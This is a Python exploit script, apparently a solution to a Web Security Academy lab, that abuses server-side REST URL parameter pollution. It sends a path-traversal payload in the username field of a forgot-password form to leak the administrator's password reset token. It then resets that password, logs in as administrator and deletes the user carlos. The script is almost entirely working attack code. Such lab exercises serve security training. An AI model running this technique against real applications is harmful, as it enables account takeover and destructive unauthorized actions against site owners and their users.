import requests
from bs4 import BeautifulSoup
import json

# Set the target lab site URL
site = '0a4f00e404de92bb80698586003c00b8.web-security-academy.net'
# Create a session to maintain cookies across requests
s = requests.Session()

# Build the forgot password page URL
forgot_url = f'https://{site}/forgot-password'
# Get the forgot password page to extract CSRF token
forgot_page = s.get(forgot_url)
# Parse the HTML response to find elements
soup = BeautifulSoup(forgot_page.text, 'html.parser')
# Extract CSRF token value from the form
csrf_token = soup.find('input', {'name': 'csrf'})['value']

# Send normal password reset request to create a reset token for administrator
s.post(forgot_url, data={'csrf': csrf_token, 'username': 'administrator'})

# Get the forgot password page again to extract fresh CSRF token
forgot_page = s.get(forgot_url)
# Parse the HTML response to find elements
soup = BeautifulSoup(forgot_page.text, 'html.parser')
# Extract fresh CSRF token value from the form
csrf_token = soup.find('input', {'name': 'csrf'})['value']

# Sketchiest Line of Code
# Prepare payload with path traversal to exploit REST URL parameter pollution
payload_data = {
    'csrf': csrf_token,
    'username': '../../v1/users/administrator/field/passwordResetToken%23'
}


# Send POST request with path traversal payload to trigger token disclosure
reset_resp = s.post(forgot_url, data=payload_data)
# Parse JSON response and extract the password reset token
reset_token = json.loads(reset_resp.text)['result']

# Build the password reset URL with the extracted token
reset_url = f'https://{site}/forgot-password?passwordResetToken={reset_token}'
# Get the password reset page to extract CSRF token for password change
reset_page = s.get(reset_url)
# Parse the password reset page HTML
soup = BeautifulSoup(reset_page.text, 'html.parser')
# Extract CSRF token value from password reset form
csrf_token = soup.find('input', {'name': 'csrf'})['value']

# Prepare password change data with all required fields including username and token
new_pass_data = {
    'csrf': csrf_token,
    'passwordResetToken': reset_token,
    'username': 'administrator',
    'new-password-1': 'newpass123',
    'new-password-2': 'newpass123'
}
# Submit password change form to set new administrator password
s.post(reset_url, data=new_pass_data)

# Build the login page URL
login_url = f'https://{site}/login'
# Get the login page to extract CSRF token
login_page = s.get(login_url)
# Parse the login page HTML
soup = BeautifulSoup(login_page.text, 'html.parser')
# Extract CSRF token value from login form
csrf_token = soup.find('input', {'name': 'csrf'})['value']

# Prepare login credentials with administrator username and new password
login_data = {
    'csrf': csrf_token,
    'username': 'administrator',
    'password': 'newpass123'
}
# Submit login form to authenticate as administrator
s.post(login_url, data=login_data)

# Send GET request to delete carlos user from admin panel
s.get(f'https://{site}/admin/delete?username=carlos')
